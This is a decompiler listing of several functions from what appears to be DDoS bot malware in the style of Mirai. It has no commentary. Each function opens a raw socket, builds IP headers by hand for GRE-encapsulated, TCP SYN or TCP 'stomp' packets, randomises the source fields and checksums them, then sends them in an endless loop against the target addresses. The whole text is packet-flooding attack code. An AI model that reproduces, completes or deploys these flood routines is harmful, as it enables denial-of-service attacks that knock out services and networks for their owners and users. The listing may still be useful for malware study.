  iVar17 = FUN_0002f5b8(2,3,6);
  if (iVar17 != -1) {
    local_2c[0] = 1;
    iVar18 = FUN_0002f570(iVar17,0,3,local_2c,4);
    if (iVar18 != -1) {
      uVar1 = uVar13 & 0xffff;
      uVar2 = uVar14 & 0xffff;
      local_2c[0] = 0;
      uVar3 = uVar12 & 0xffff;
      if (param_1 != 0) {
        iVar18 = iVar15 * 0x10000;
        uVar22 = (ushort)((uint)(iVar18 + 0x1c0000) >> 8) |
                 (ushort)(byte)((uint)(iVar18 + 0x1c0000) >> 0x18);
        do {
          iVar20 = local_2c[0];
          uVar19 = FUN_00030140(0x5e6,4);
          *(undefined4 *)(iVar11 + iVar20 * 4) = uVar19;
          pbVar23 = *(byte **)(iVar11 + local_2c[0] * 4);
          *pbVar23 = *pbVar23 & 0x4f | 0x40;
          *pbVar23 = *pbVar23 & 0xf5 | 5;
          pbVar23[1] = bVar4;
          bVar24 = cVar6 != '\0';
          pbVar23[8] = bVar5;
          if (bVar24) {
            pbVar23[6] = 0x40;
            pbVar23[7] = 0;
          }
          pbVar23[9] = 0x2f;
          *(ushort *)(pbVar23 + 4) = (ushort)((uVar3 << 0x18) >> 0x10) | (ushort)(byte)(uVar12 >> 8)
          ;
          *(ushort *)(pbVar23 + 2) =
               (ushort)((uint)((iVar18 + 0x340000) * 0x100) >> 0x10) |
               (ushort)(byte)((uint)(iVar18 + 0x340000) >> 0x18);
          pbVar23[0x16] = 8;
          pbVar23[0x17] = 0;
          *(int *)(pbVar23 + 0xc) = iVar16;
          uVar19 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          pbVar23[0x18] = pbVar23[0x18] & 0x4f | 0x40;
          pbVar23[0x18] = pbVar23[0x18] & 0xf5 | 5;
          *(undefined4 *)(pbVar23 + 0x10) = uVar19;
          pbVar23[0x19] = bVar4;
          *(ushort *)(pbVar23 + 0x1a) = uVar22;
          *(ushort *)(pbVar23 + 0x1c) =
               (ushort)((~uVar3 << 0x18) >> 0x10) | (ushort)(byte)(~uVar3 >> 8);
          uVar21 = uVar22;
          if (bVar24) {
            uVar21 = 0x40;
          }
          pbVar23[0x20] = bVar5;
          if (bVar24) {
            *(ushort *)(pbVar23 + 0x1e) = uVar21;
          }
          pbVar23[0x21] = 0x11;
          iVar20 = FUN_000207f0();
          if (cVar8 == '\0') {
            *(uint *)(pbVar23 + 0x28) = ~(iVar20 - 0x400U);
          }
          else {
            *(undefined4 *)(pbVar23 + 0x28) = *(undefined4 *)(pbVar23 + 0x10);
          }
          *(int *)(pbVar23 + 0x24) = iVar20;
          local_2c[0] = local_2c[0] + 1;
          *(ushort *)(pbVar23 + 0x30) =
               (ushort)((uint)((iVar18 + 0x80000) * 0x100) >> 0x10) |
               (ushort)(byte)((uint)(iVar18 + 0x80000) >> 0x18);
          *(ushort *)(pbVar23 + 0x2c) =
               (ushort)((uVar1 << 0x18) >> 0x10) | (ushort)(byte)(uVar13 >> 8);
          *(ushort *)(pbVar23 + 0x2e) =
               (ushort)((uVar2 << 0x18) >> 0x10) | (ushort)(byte)(uVar14 >> 8);
        } while (local_2c[0] < param_1);
      }
      do {
        do {
          local_7c = iVar15 + 8;
          local_2c[0] = 0;
        } while (param_1 == 0);
        do {
          iVar18 = local_2c[0] * 0x18 + param_2;
          iVar20 = *(int *)(iVar11 + local_2c[0] * 4);
          if (*(byte *)(iVar18 + 0x14) < 0x20) {
            uVar13 = *(uint *)(iVar18 + 0x10);
            uVar12 = FUN_000207f0();
            uVar12 = (uVar13 >> 0x18 | (uVar13 & 0xff0000) >> 8 | (uVar13 & 0xff00) << 8 |
                     uVar13 << 0x18) + (uVar12 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14));
            *(uint *)(iVar20 + 0x10) =
                 uVar12 >> 0x18 | (uVar12 & 0xff0000) >> 8 | (uVar12 & 0xff00) << 8 |
                 uVar12 * 0x1000000;
            if (iVar16 != -1) goto LAB_0000ca3c;
LAB_0000cb90:
            uVar19 = FUN_000207f0();
            *(undefined4 *)(iVar20 + 0xc) = uVar19;
            if (uVar3 != 0xffff) goto LAB_0000ca4c;
LAB_0000cba8:
            sVar10 = FUN_000207f0();
            *(short *)(iVar20 + 4) = sVar10;
            *(ushort *)(iVar20 + 0x1c) = ~(sVar10 - 1000U);
            if (uVar1 != 0xffff) goto LAB_0000ca58;
LAB_0000cbd0:
            uVar9 = FUN_000207f0();
            *(undefined2 *)(iVar20 + 0x2c) = uVar9;
            if (uVar2 != 0xffff) goto LAB_0000ca64;
LAB_0000cbe4:
            uVar9 = FUN_000207f0();
            uVar19 = extraout_r3;
            if (cVar8 != '\0') {
              uVar19 = *(undefined4 *)(iVar20 + 0x10);
            }
            *(undefined2 *)(iVar20 + 0x2e) = uVar9;
            if (cVar8 == '\0') goto LAB_0000cc00;
            *(undefined4 *)(iVar20 + 0x28) = uVar19;
          }
          else {
            if (iVar16 == -1) goto LAB_0000cb90;
LAB_0000ca3c:
            if (uVar3 == 0xffff) goto LAB_0000cba8;
LAB_0000ca4c:
            if (uVar1 == 0xffff) goto LAB_0000cbd0;
LAB_0000ca58:
            if (uVar2 == 0xffff) goto LAB_0000cbe4;
LAB_0000ca64:
            if (cVar8 == '\0') {
LAB_0000cc00:
              uVar19 = FUN_000207f0();
              *(undefined4 *)(iVar20 + 0x28) = uVar19;
            }
            else {
              *(undefined4 *)(iVar20 + 0x28) = *(undefined4 *)(iVar20 + 0x10);
            }
          }
          if (cVar7 != '\0') {
            FUN_0002084c(iVar20 + 0x34,iVar15);
          }
          *(undefined2 *)(iVar20 + 10) = 0;
          uVar9 = FUN_0000f408(iVar20,0x14);
          *(undefined2 *)(iVar20 + 10) = uVar9;
          *(undefined2 *)(iVar20 + 0x22) = 0;
          uVar9 = FUN_0000f408(iVar20 + 0x18,0x14);
          *(undefined2 *)(iVar20 + 0x22) = uVar9;
          *(undefined2 *)(iVar20 + 0x32) = 0;
          uVar9 = FUN_0000f458(iVar20 + 0x18,iVar20 + 0x2c,*(undefined2 *)(iVar20 + 0x30),local_7c);
          iVar18 = local_2c[0] * 0x18 + param_2;
          *(undefined4 *)(iVar18 + 4) = *(undefined4 *)(iVar20 + 0x10);
          *(undefined2 *)(iVar20 + 0x32) = uVar9;
          *(undefined2 *)(local_2c[0] * 0x18 + param_2) = 2;
          *(undefined2 *)(iVar18 + 2) = 0;
          FUN_0002f4e8(iVar17,iVar20,iVar15 + 0x34,0x4000,iVar18,0x10);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < param_1);
      } while( true );
    }
    FUN_00032800(iVar17);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000cc54 @ 0000cc54
// ---------------------------------------------------------

void FUN_0000cc54(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  char cVar10;
  ushort uVar11;
  ushort uVar12;
  undefined2 uVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  uint uVar19;
  int iVar20;
  undefined4 uVar21;
  ushort uVar22;
  int iVar23;
  uint uVar24;
  byte *pbVar25;
  byte *unaff_r8;
  undefined1 auStack_150 [20];
  ushort local_13c;
  byte local_12f;
  undefined1 auStack_50 [4];
  uint local_4c;
  undefined2 local_40;
  ushort local_3e;
  uint local_3c;
  undefined4 local_30;
  int local_2c [2];
  
  iVar14 = FUN_00030140(param_1,0x10);
  iVar15 = FUN_00030140(param_1,4);
  bVar1 = FUN_0000ab54(param_3,param_4,2,0);
  uVar11 = FUN_0000ab54(param_3,param_4,3,0xffff);
  bVar2 = FUN_0000ab54(param_3,param_4,4,0x40);
  cVar3 = FUN_0000ab54(param_3,param_4,5,1);
  uVar12 = FUN_0000ab54(param_3,param_4,7,0xffff);
  bVar4 = FUN_0000ab54(param_3,param_4,0xb,0);
  bVar5 = FUN_0000ab54(param_3,param_4,0xc,1);
  bVar6 = FUN_0000ab54(param_3,param_4,0xd,1);
  bVar7 = FUN_0000ab54(param_3,param_4,0xe,0);
  bVar8 = FUN_0000ab54(param_3,param_4,0xf,0);
  bVar9 = FUN_0000ab54(param_3,param_4,0x10,0);
  iVar16 = FUN_0000ab54(param_3,param_4,0,0x300);
  cVar10 = FUN_0000ab54(param_3,param_4,1,1);
  iVar17 = FUN_0002f5b8(2,3,6);
  if (iVar17 != -1) {
    local_2c[0] = 1;
    iVar18 = FUN_0002f570(iVar17,0,3,local_2c,4);
    if (iVar18 != -1) {
      local_2c[0] = 0;
      if (param_1 != 0) {
        do {
          iVar18 = FUN_0002f5b8(2,1,0);
          while (iVar18 != -1) {
            uVar19 = FUN_000283a0(iVar18,3,0);
            FUN_000283a0(iVar18,4,uVar19 | 0x800);
            local_40 = 2;
            iVar23 = local_2c[0] * 0x18 + param_2;
            if (*(byte *)(iVar23 + 0x14) < 0x20) {
              uVar24 = *(uint *)(iVar23 + 0x10);
              uVar19 = FUN_000207f0();
              uVar19 = (uVar24 >> 0x18 | (uVar24 & 0xff0000) >> 8 | (uVar24 & 0xff00) << 8 |
                       uVar24 << 0x18) + (uVar19 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14))
              ;
              local_3c = uVar19 >> 0x18 | (uVar19 & 0xff0000) >> 8 | (uVar19 & 0xff00) << 8 |
                         uVar19 * 0x1000000;
            }
            else {
              local_3c = *(uint *)(iVar23 + 0x10);
            }
            if (uVar12 == 0xffff) {
              local_3e = FUN_000207f0();
            }
            else {
              local_3e = uVar12 >> 8 | uVar12 << 8;
            }
            FUN_0002f0e0(iVar18,&local_40,0x10);
            iVar23 = FUN_00028b7c(0);
            do {
              local_30 = 0x10;
              uVar19 = FUN_0002f360(iVar17,auStack_150,0x100,0x4000,auStack_50,&local_30);
              iVar20 = local_2c[0];
              if (uVar19 == 0xffffffff) {
                return;
              }
              if ((0x28 < uVar19 && local_4c == local_3c) && (local_13c == local_3e)) {
                if ((local_12f & 0x12) == 0x12) {
                  *(uint *)(iVar14 + local_2c[0] * 0x10) = local_3c;
                  uVar19 = *(uint *)(unaff_r8 + 4);
                  iVar18 = local_2c[0] * 0x10 + iVar14;
                  *(uint *)(iVar18 + 4) =
                       uVar19 >> 0x18 | (uVar19 & 0xff0000) >> 8 | (uVar19 & 0xff00) << 8 |
                       uVar19 << 0x18;
                  uVar19 = *(uint *)(unaff_r8 + 8);
                  uVar13 = *(undefined2 *)(unaff_r8 + 2);
                  *(ushort *)(iVar18 + 0xe) = local_13c;
                  *(undefined2 *)(iVar18 + 0xc) = uVar13;
                  *(uint *)(iVar18 + 8) =
                       uVar19 >> 0x18 | (uVar19 & 0xff0000) >> 8 | (uVar19 & 0xff00) << 8 |
                       uVar19 << 0x18;
                  uVar21 = FUN_0002f808(iVar16 + 0x28);
                  *(undefined4 *)(iVar15 + iVar20 * 4) = uVar21;
                  pbVar25 = *(byte **)(iVar15 + local_2c[0] * 4);
                  *pbVar25 = *pbVar25 & 0x4f | 0x40;
                  iVar18 = (iVar16 + 0x28) * 0x10000;
                  uVar22 = (ushort)((uint)iVar18 >> 8) | (ushort)(byte)((uint)iVar18 >> 0x18);
                  *pbVar25 = *pbVar25 & 0xf5 | 5;
                  pbVar25[1] = bVar1;
                  *(ushort *)(pbVar25 + 4) = uVar11 >> 8 | uVar11 << 8;
                  *(ushort *)(pbVar25 + 2) = uVar22;
                  if (cVar3 != '\0') {
                    uVar22 = 0x40;
                  }
                  pbVar25[8] = bVar2;
                  pbVar25[9] = 6;
                  if (cVar3 != '\0') {
                    *(ushort *)(pbVar25 + 6) = uVar22;
                  }
                  *(undefined4 *)(pbVar25 + 0xc) = *DAT_0000d404;
                  iVar18 = local_2c[0] * 0x10 + iVar14;
                  *(undefined4 *)(pbVar25 + 0x10) = *(undefined4 *)(iVar14 + local_2c[0] * 0x10);
                  uVar21 = *(undefined4 *)(iVar18 + 8);
                  *(undefined2 *)(pbVar25 + 0x14) = *(undefined2 *)(iVar18 + 0xc);
                  unaff_r8 = pbVar25 + 0x14;
                  *(undefined4 *)(pbVar25 + 0x18) = uVar21;
                  uVar21 = *(undefined4 *)(iVar18 + 4);
                  uVar13 = *(undefined2 *)(iVar18 + 0xe);
                  pbVar25[0x21] = pbVar25[0x21] | 1;
                  *(undefined2 *)(pbVar25 + 0x16) = uVar13;
                  *(undefined4 *)(pbVar25 + 0x1c) = uVar21;
                  pbVar25[0x20] = pbVar25[0x20] & 0x8f | 0x80;
                  pbVar25[0x21] = pbVar25[0x21] | 0x10;
                  uVar13 = FUN_000207f0();
                  pbVar25[0x21] = pbVar25[0x21] & 0xdf | (bVar4 & 1) << 5;
                  pbVar25[0x21] = pbVar25[0x21] & 0xef | (bVar5 & 1) << 4;
                  pbVar25[0x21] = pbVar25[0x21] & 0xf7 | (bVar6 & 1) << 3;
                  pbVar25[0x21] = pbVar25[0x21] & 0xfb | (bVar7 & 1) << 2;
                  pbVar25[0x21] = pbVar25[0x21] & 0xfd | (bVar8 & 1) << 1;
                  pbVar25[0x21] = bVar9 & 1 | pbVar25[0x21] & 0xfe;
                  *(undefined2 *)(pbVar25 + 0x22) = uVar13;
                  FUN_0002084c(pbVar25 + 0x28,iVar16);
                  goto LAB_0000cfec;
                }
                if ((local_12f & 5) != 0) break;
              }
              iVar20 = FUN_00028b7c();
            } while (iVar20 - iVar23 < 0xb);
            FUN_00032800(iVar18);
            iVar18 = FUN_0002f5b8(2,1,0);
          }
LAB_0000cfec:
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < param_1);
      }
      uVar19 = iVar16 * 0x10000 + 0x140000;
      do {
        do {
        } while (param_1 == 0);
        do {
          local_2c[0] = 0;
          do {
            iVar18 = *(int *)(iVar15 + local_2c[0] * 4);
            if (uVar11 == 0xffff) {
              uVar13 = FUN_000207f0();
              *(undefined2 *)(iVar18 + 4) = uVar13;
            }
            if (cVar10 != '\0') {
              FUN_0002084c(iVar18 + 0x28,iVar16);
            }
            *(undefined2 *)(iVar18 + 10) = 0;
            uVar13 = FUN_0000f408(iVar18,0x14);
            iVar23 = local_2c[0] * 0x10 + iVar14;
            uVar24 = *(int *)(iVar23 + 4) << 0x10;
            *(int *)(iVar23 + 4) = *(int *)(iVar23 + 4) + 1;
            *(uint *)(iVar18 + 0x18) = uVar24 >> 8 & 0xff00 | uVar24 >> 0x18;
            uVar24 = *(int *)(iVar23 + 8) << 0x10;
            *(uint *)(iVar18 + 0x1c) = uVar24 >> 8 & 0xff00 | uVar24 >> 0x18;
            *(undefined2 *)(iVar18 + 10) = uVar13;
            *(undefined2 *)(iVar18 + 0x24) = 0;
            uVar13 = FUN_0000f458(iVar18,iVar18 + 0x14,uVar19 * 0x100 >> 0x10 | uVar19 >> 0x18,
                                  iVar16 + 0x14);
            *(undefined2 *)(iVar18 + 0x24) = uVar13;
            iVar23 = local_2c[0] * 0x18 + param_2;
            *(undefined2 *)(iVar23 + 2) = *(undefined2 *)(iVar18 + 0x16);
            FUN_0002f4e8(iVar17,iVar18,iVar16 + 0x28,0x4000,iVar23,0x10);
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < param_1);
        } while (param_1 != 0);
      } while( true );
    }
    FUN_00032800(iVar17);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000d408 @ 0000d408
// ---------------------------------------------------------

/* WARNING: Type propagation algorithm not settling */

void FUN_0000d408(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  char cVar10;
  undefined2 uVar11;
  int iVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  int iVar21;
  undefined4 uVar22;
  uint uVar23;
  byte extraout_r3;
  byte bVar24;
  uint uVar25;
  byte *pbVar26;
  int iVar27;
  int local_8c;
  int local_2c [2];
  
  iVar12 = FUN_00030140(param_1,4);
  bVar1 = FUN_0000ab54(param_3,param_4,2,0);
  uVar13 = FUN_0000ab54(param_3,param_4,3,0xffff);
  bVar2 = FUN_0000ab54(param_3,param_4,4,0x40);
  cVar3 = FUN_0000ab54(param_3,param_4,5,0);
  uVar14 = FUN_0000ab54(param_3,param_4,6,0xffff);
  uVar15 = FUN_0000ab54(param_3,param_4,7,0xffff);
  iVar16 = FUN_0000ab54(param_3,param_4,0x11,0xffff);
  iVar17 = FUN_0000ab54(param_3,param_4,0x12,0xffff);
  bVar4 = FUN_0000ab54(param_3,param_4,0xb,0);
  bVar5 = FUN_0000ab54(param_3,param_4,0xc,1);
  bVar6 = FUN_0000ab54(param_3,param_4,0xd,0);
  bVar7 = FUN_0000ab54(param_3,param_4,0xe,0);
  bVar8 = FUN_0000ab54(param_3,param_4,0xf,0);
  bVar9 = FUN_0000ab54(param_3,param_4,0x10,0);
  iVar18 = FUN_0000ab54(param_3,param_4,0,0x200);
  cVar10 = FUN_0000ab54(param_3,param_4,1,1);
  iVar19 = FUN_0000ab28(param_3,param_4,0x19,*DAT_0000dafc);
  iVar20 = FUN_0002f5b8(2,3,6);
  if (iVar20 != -1) {
    local_2c[0] = 1;
    iVar21 = FUN_0002f570(iVar20,0,3,local_2c,4);
    if (iVar21 != -1) {
      local_2c[0] = 0;
      if (param_1 == 0) {
        local_8c = iVar18 << 0x10;
      }
      else {
        local_8c = iVar18 * 0x10000;
        do {
          iVar21 = local_2c[0];
          uVar22 = FUN_00030140(0x5e6,1);
          *(undefined4 *)(iVar12 + iVar21 * 4) = uVar22;
          pbVar26 = *(byte **)(iVar12 + local_2c[0] * 4);
          *pbVar26 = *pbVar26 & 0x4f | 0x40;
          *pbVar26 = *pbVar26 & 0xf5 | 5;
          pbVar26[1] = bVar1;
          if (cVar3 != '\0') {
            pbVar26[6] = 0x40;
            pbVar26[7] = 0;
          }
          pbVar26[8] = bVar2;
          pbVar26[9] = 6;
          *(int *)(pbVar26 + 0xc) = iVar19;
          uVar22 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          *(ushort *)(pbVar26 + 2) =
               (ushort)((uint)((local_8c + 0x280000) * 0x100) >> 0x10) |
               (ushort)(byte)((uint)(local_8c + 0x280000) >> 0x18);
          *(ushort *)(pbVar26 + 4) =
               (ushort)(((uVar13 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar13 >> 8);
          *(undefined4 *)(pbVar26 + 0x10) = uVar22;
          *(ushort *)(pbVar26 + 0x14) =
               (ushort)(((uVar14 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar14 >> 8);
          pbVar26[0x20] = pbVar26[0x20] & 0x5f | 0x50;
          pbVar26[0x21] = pbVar26[0x21] & 0xdf | (bVar4 & 1) << 5;
          *(uint *)(pbVar26 + 0x18) =
               (uint)(iVar16 << 0x18) >> 0x10 | (uint)(iVar16 << 0x10) >> 0x18;
          *(ushort *)(pbVar26 + 0x16) =
               (ushort)(((uVar15 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar15 >> 8);
          pbVar26[0x21] = pbVar26[0x21] & 0xef | (bVar5 & 1) << 4;
          pbVar26[0x21] = pbVar26[0x21] & 0xf7 | (bVar6 & 1) << 3;
          pbVar26[0x21] = pbVar26[0x21] & 0xfb | (bVar7 & 1) << 2;
          pbVar26[0x21] = pbVar26[0x21] & 0xfd | (bVar8 & 1) << 1;
          pbVar26[0x21] = bVar9 & 1 | pbVar26[0x21] & 0xfe;
          uVar11 = FUN_000207f0();
          bVar24 = extraout_r3;
          if (bVar6 != 0) {
            bVar24 = pbVar26[0x21] | 8;
          }
          *(undefined2 *)(pbVar26 + 0x22) = uVar11;
          if (bVar6 != 0) {
            pbVar26[0x21] = bVar24;
          }
          FUN_0002084c(pbVar26 + 0x28,iVar18);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_2c[0] = 0;
          do {
            iVar21 = local_2c[0] * 0x18 + param_2;
            iVar27 = *(int *)(iVar12 + local_2c[0] * 4);
            if (*(byte *)(iVar21 + 0x14) < 0x20) {
              uVar25 = *(uint *)(iVar21 + 0x10);
              uVar23 = FUN_000207f0();
              uVar23 = (uVar25 >> 0x18 | (uVar25 & 0xff0000) >> 8 | (uVar25 & 0xff00) << 8 |
                       uVar25 << 0x18) + (uVar23 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14))
              ;
              *(uint *)(iVar27 + 0x10) =
                   uVar23 >> 0x18 | (uVar23 & 0xff0000) >> 8 | (uVar23 & 0xff00) << 8 |
                   uVar23 * 0x1000000;
            }
            if (iVar19 == -1) {
              uVar22 = FUN_000207f0();
              *(undefined4 *)(iVar27 + 0xc) = uVar22;
            }
            if ((uVar13 & 0xffff) == 0xffff) {
              uVar11 = FUN_000207f0();
              *(undefined2 *)(iVar27 + 4) = uVar11;
            }
            if ((uVar14 & 0xffff) == 0xffff) {
              uVar11 = FUN_000207f0();
              *(undefined2 *)(iVar27 + 0x14) = uVar11;
            }
            if ((uVar15 & 0xffff) == 0xffff) {
              uVar11 = FUN_000207f0();
              *(undefined2 *)(iVar27 + 0x16) = uVar11;
            }
            if (iVar16 == 0xffff) {
              uVar22 = FUN_000207f0();
              *(undefined4 *)(iVar27 + 0x18) = uVar22;
            }
            if (iVar17 == 0xffff) {
              uVar22 = FUN_000207f0();
              *(undefined4 *)(iVar27 + 0x1c) = uVar22;
            }
            if (cVar10 != '\0') {
              FUN_0002084c(iVar27 + 0x28,iVar18);
            }
            *(undefined2 *)(iVar27 + 10) = 0;
            uVar11 = FUN_0000f408(iVar27,0x14);
            *(undefined2 *)(iVar27 + 10) = uVar11;
            *(undefined2 *)(iVar27 + 0x24) = 0;
            uVar11 = FUN_0000f458(iVar27,iVar27 + 0x14,
                                  (local_8c + 0x140000U) * 0x100 >> 0x10 |
                                  local_8c + 0x140000U >> 0x18,iVar18 + 0x14);
            *(undefined2 *)(iVar27 + 0x24) = uVar11;
            iVar21 = local_2c[0] * 0x18 + param_2;
            *(undefined2 *)(iVar21 + 2) = *(undefined2 *)(iVar27 + 0x16);
            FUN_0002f4e8(iVar20,iVar27,iVar18 + 0x28,0x4000,iVar21,0x10);
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < param_1);
        } while (param_1 != 0);
      } while( true );
    }
    FUN_00032800(iVar20);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000db00 @ 0000db00
// ---------------------------------------------------------

/* WARNING: Type propagation algorithm not settling */

void FUN_0000db00(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  undefined2 uVar10;
  int iVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  undefined4 uVar20;
  uint uVar21;
  ushort uVar22;
  byte *pbVar23;
  uint uVar24;
  int iVar25;
  int local_2c [2];
  
  iVar11 = FUN_00030140(param_1,4);
  bVar1 = FUN_0000ab54(param_3,param_4,2,0);
  uVar12 = FUN_0000ab54(param_3,param_4,3,0xffff);
  bVar2 = FUN_0000ab54(param_3,param_4,4,0x40);
  cVar3 = FUN_0000ab54(param_3,param_4,5,1);
  uVar13 = FUN_0000ab54(param_3,param_4,6,0xffff);
  uVar14 = FUN_0000ab54(param_3,param_4,7,0xffff);
  iVar15 = FUN_0000ab54(param_3,param_4,0x11,0xffff);
  iVar16 = FUN_0000ab54(param_3,param_4,0x12,0);
  bVar4 = FUN_0000ab54(param_3,param_4,0xb,0);
  bVar5 = FUN_0000ab54(param_3,param_4,0xc,0);
  bVar6 = FUN_0000ab54(param_3,param_4,0xd,0);
  bVar7 = FUN_0000ab54(param_3,param_4,0xe,0);
  bVar8 = FUN_0000ab54(param_3,param_4,0xf,1);
  bVar9 = FUN_0000ab54(param_3,param_4,0x10,0);
  iVar17 = FUN_0000ab28(param_3,param_4,0x19,*DAT_0000e1a8);
  iVar18 = FUN_0002f5b8(2,3,6);
  if (iVar18 != -1) {
    local_2c[0] = 1;
    iVar19 = FUN_0002f570(iVar18,0,3,local_2c,4);
    if (iVar19 != -1) {
      local_2c[0] = 0;
      if (param_1 != 0) {
        do {
          iVar19 = local_2c[0];
          uVar20 = FUN_00030140(0x80,1);
          *(undefined4 *)(iVar11 + iVar19 * 4) = uVar20;
          pbVar23 = *(byte **)(iVar11 + local_2c[0] * 4);
          *pbVar23 = *pbVar23 & 0x4f | 0x40;
          *pbVar23 = *pbVar23 & 0xf5 | 5;
          pbVar23[1] = bVar1;
          pbVar23[8] = bVar2;
          pbVar23[2] = 0;
          pbVar23[3] = 0x3c;
          uVar22 = (ushort)bVar2;
          if (cVar3 != '\0') {
            uVar22 = 0x40;
          }
          pbVar23[9] = 6;
          if (cVar3 != '\0') {
            *(ushort *)(pbVar23 + 6) = uVar22;
          }
          *(int *)(pbVar23 + 0xc) = iVar17;
          uVar20 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          *(ushort *)(pbVar23 + 4) = (ushort)(byte)(uVar12 >> 8) | (ushort)((uVar12 & 0xff) << 8);
          *(undefined4 *)(pbVar23 + 0x10) = uVar20;
          *(ushort *)(pbVar23 + 0x14) =
               (ushort)(((uVar13 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar13 >> 8);
          pbVar23[0x20] = pbVar23[0x20] & 0xaf | 0xa0;
          pbVar23[0x21] = pbVar23[0x21] & 0xdf | (bVar4 & 1) << 5;
          *(uint *)(pbVar23 + 0x18) =
               (uint)(iVar15 << 0x18) >> 0x10 | (uint)(iVar15 << 0x10) >> 0x18;
          pbVar23[0x21] = pbVar23[0x21] & 0xef | (bVar5 & 1) << 4;
          *(ushort *)(pbVar23 + 0x16) =
               (ushort)(((uVar14 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar14 >> 8);
          pbVar23[0x21] = pbVar23[0x21] & 0xf7 | (bVar6 & 1) << 3;
          pbVar23[0x21] = pbVar23[0x21] & 0xfb | (bVar7 & 1) << 2;
          pbVar23[0x21] = pbVar23[0x21] & 0xfd | (bVar8 & 1) << 1;
          pbVar23[0x21] = bVar9 & 1 | pbVar23[0x21] & 0xfe;
          pbVar23[0x28] = 2;
          pbVar23[0x29] = 4;
          uVar21 = FUN_000207f0();
          iVar19 = ((uVar21 & 0xf) + 0x578) * 0x10000;
          *(ushort *)(pbVar23 + 0x2a) =
               (ushort)((uint)iVar19 >> 8) | (ushort)(byte)((uint)iVar19 >> 0x18);
          pbVar23[0x2c] = 4;
          pbVar23[0x2e] = 8;
          pbVar23[0x2f] = 10;
          pbVar23[0x2d] = 2;
          uVar20 = FUN_000207f0();
          pbVar23[0x3b] = 6;
          *(undefined4 *)(pbVar23 + 0x30) = uVar20;
          pbVar23[0x34] = 0;
          pbVar23[0x35] = 0;
          pbVar23[0x36] = 0;
          pbVar23[0x37] = 0;
          pbVar23[0x38] = 1;
          pbVar23[0x3a] = 3;
          pbVar23[0x39] = 3;
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_2c[0] = 0;
          do {
            iVar19 = local_2c[0] * 0x18 + param_2;
            iVar25 = *(int *)(iVar11 + local_2c[0] * 4);
            if (*(byte *)(iVar19 + 0x14) < 0x20) {
              uVar24 = *(uint *)(iVar19 + 0x10);
              uVar21 = FUN_000207f0();
              uVar21 = (uVar24 >> 0x18 | (uVar24 & 0xff0000) >> 8 | (uVar24 & 0xff00) << 8 |
                       uVar24 << 0x18) + (uVar21 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14))
              ;
              *(uint *)(iVar25 + 0x10) =
                   uVar21 >> 0x18 | (uVar21 & 0xff0000) >> 8 | (uVar21 & 0xff00) << 8 |
                   uVar21 * 0x1000000;
            }
            if (iVar17 == -1) {
              uVar20 = FUN_000207f0();
              *(undefined4 *)(iVar25 + 0xc) = uVar20;
            }
            if ((uVar12 & 0xffff) == 0xffff) {
              uVar10 = FUN_000207f0();
              *(undefined2 *)(iVar25 + 4) = uVar10;
            }
            if ((uVar13 & 0xffff) == 0xffff) {
              uVar10 = FUN_000207f0();
              *(undefined2 *)(iVar25 + 0x14) = uVar10;
            }
            if ((uVar14 & 0xffff) == 0xffff) {
              uVar10 = FUN_000207f0();
              *(undefined2 *)(iVar25 + 0x16) = uVar10;
            }
            if (iVar15 == 0xffff) {
              uVar20 = FUN_000207f0();
              *(undefined4 *)(iVar25 + 0x18) = uVar20;
            }
            if (iVar16 == 0xffff) {
              uVar20 = FUN_000207f0();
              *(undefined4 *)(iVar25 + 0x1c) = uVar20;
            }
            if (bVar4 != 0) {
              uVar10 = FUN_000207f0();
              *(undefined2 *)(iVar25 + 0x26) = uVar10;
            }
            *(undefined2 *)(iVar25 + 10) = 0;
            uVar10 = FUN_0000f408(iVar25,0x14);
            *(undefined2 *)(iVar25 + 10) = uVar10;
            *(undefined2 *)(iVar25 + 0x24) = 0;
            uVar10 = FUN_0000f458(iVar25,iVar25 + 0x14,0x2800,0x28);
            *(undefined2 *)(iVar25 + 0x24) = uVar10;
            iVar19 = local_2c[0] * 0x18 + param_2;
            *(undefined2 *)(iVar19 + 2) = *(undefined2 *)(iVar25 + 0x16);
            FUN_0002f4e8(iVar18,iVar25,0x3c,0x4000,iVar19,0x10);
